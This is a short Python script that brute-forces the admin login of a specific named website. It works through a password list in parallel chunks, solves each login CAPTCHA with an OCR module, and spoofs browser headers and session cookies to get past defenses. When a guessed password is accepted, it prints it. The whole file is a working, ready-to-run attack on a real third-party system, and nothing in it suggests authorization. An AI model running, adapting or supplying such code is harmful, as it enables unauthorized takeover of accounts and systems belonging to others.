import sys,time,random,string,requests,urllib.parse,os
sys.path.insert(0,os.path.dirname(os.path.abspath(__file__)))
import ocr3
i=int(sys.argv[1]); n=int(sys.argv[2])
pws=[l.strip() for l in open(os.path.join(os.path.dirname(os.path.abspath(__file__)),"pw.txt")) if l.strip()]
chunk=pws[i::n]
BASE="https://zhiliuai.org"
UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
def newsid(): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(26))
def one(pw):
    for _ in range(3):
        s=newsid()
        h={"cookie":f"ACG-SHOP={s}","referer":BASE+"/admin/authentication/login","user-agent":UA}
        try:
            r=requests.get(BASE+"/user/captcha/image?action=adminLogin",headers=h,timeout=25)
            if r.content[:8]!=b'\x89PNG\r\n\x1a\n': continue
            open("c.png","wb").write(r.content)
            code,_=ocr3.read("c.png")
            h2=dict(h); h2["origin"]=BASE
            r2=requests.post(BASE+"/admin/api/authentication/login",data={"email":"admin@zhiliuai.org","password":pw,"captcha":code},headers=h2,timeout=25)
            j=r2.json(); msg=j.get("msg","")
            if "验证码" in msg: continue
            return msg,j
        except Exception as e:
            time.sleep(0.3)
    return "FAIL",{}
for pw in chunk:
    msg,j=one(pw)
    print(f"TRY\t{pw}\t{msg}",flush=True)
    if j.get("code")==200:
        print(f"FOUND\t{pw}\t{j}",flush=True)
